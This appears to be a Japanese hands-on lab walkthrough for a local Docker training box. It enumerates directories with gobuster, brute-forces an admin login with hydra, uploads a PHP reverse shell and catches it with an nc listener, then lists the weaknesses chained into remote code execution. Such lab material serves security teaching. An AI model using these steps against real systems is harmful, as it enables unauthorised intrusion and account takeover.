# 01. box1 — gobuster → hydra → アップロード → リバースシェル

> 攻撃箱→対象は **`box1-web.local`（ポート80）** で到達（Docker 組み込み DNS の `.local` エイリアス。
> 短いサービス名 `box1-web` でも可）。ブラウザ操作は**ホストの `http://localhost:8080`**。
> 辞書は SecLists を使う（未取得なら `docs/handson/00-setup.md` の clone を先に）。

## 0. 準備
```bash
make up
make attack          # 攻撃箱に入る
# 初回のみ: SecLists を取得
git clone --depth 1 https://github.com/danielmiessler/SecLists.git ~/SecLists
```

## 1. ディレクトリ列挙（gobuster）
```bash
gobuster dir -u http://box1-web.local/ -w ~/SecLists/Discovery/Web-Content/common.txt
```
→ `/admin_login`（ログイン）と `/admin`（要認証）が見える。

## 2. ブルートフォース（hydra）
```bash
# rockyou-50 の場所を確認してから使う
WL=$(find ~/SecLists -iname 'rockyou-50*.txt' | head -1)
hydra -l admin -P "$WL" box1-web.local \
  http-post-form "/admin_login/:username=^USER^&password=^PASS^:Invalid credentials"
```
→ `admin:funfun`。

## 3. ログイン → アップロード機能
ブラウザで `http://localhost:8080/admin_login/` にログイン → `/admin/` にアップロードフォーム。

## 4. 追加列挙（任意）
```bash
gobuster dir -u http://box1-web.local/admin/ -w ~/SecLists/Discovery/Web-Content/common.txt
```
→ `/admin/uploads/`（一覧が見える・未認証で閲覧可）。ダッシュボードのリンクからも辿れる。

## 5. リバースシェルの設置
```bash
# 攻撃箱で待ち受け（別ターミナル or tmux）
nc -lvnp 4444
```
`/admin/` のフォームから `~/exploits/box1/php-reverse-shell.php` をアップロード。

## 6. 発火
ブラウザで `http://localhost:8080/admin/uploads/php-reverse-shell.php` にアクセス
→ 攻撃箱に **www-data** のシェルが返る。

## 学びどころ
弱資格情報 / 無制限アップロード / アップロード先での PHP 実行＋一覧露出、の 3 つが連鎖して RCE になる。
